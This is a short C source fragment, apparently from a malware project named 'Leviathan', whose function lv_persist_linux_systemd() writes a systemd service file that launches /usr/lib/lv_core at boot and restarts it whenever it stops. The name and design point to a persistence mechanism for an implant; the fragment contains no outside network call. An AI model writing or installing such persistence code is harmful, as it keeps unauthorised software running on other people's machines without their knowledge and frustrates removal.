#ifdef __linux__
#include "../include/leviathan.h"
void lv_persist_linux_systemd(void){int f=open("/etc/systemd/system/lv.service",O_WRONLY|O_CREAT,0644);if(f>=0){const char*s="[Unit]\nDescription=Leviathan Core\n[Service]\nExecStart=/usr/lib/lv_core\nRestart=always\n[Install]\nWantedBy=multi-user.target\n";write(f,s,strlen(s));close(f);}}
#endif
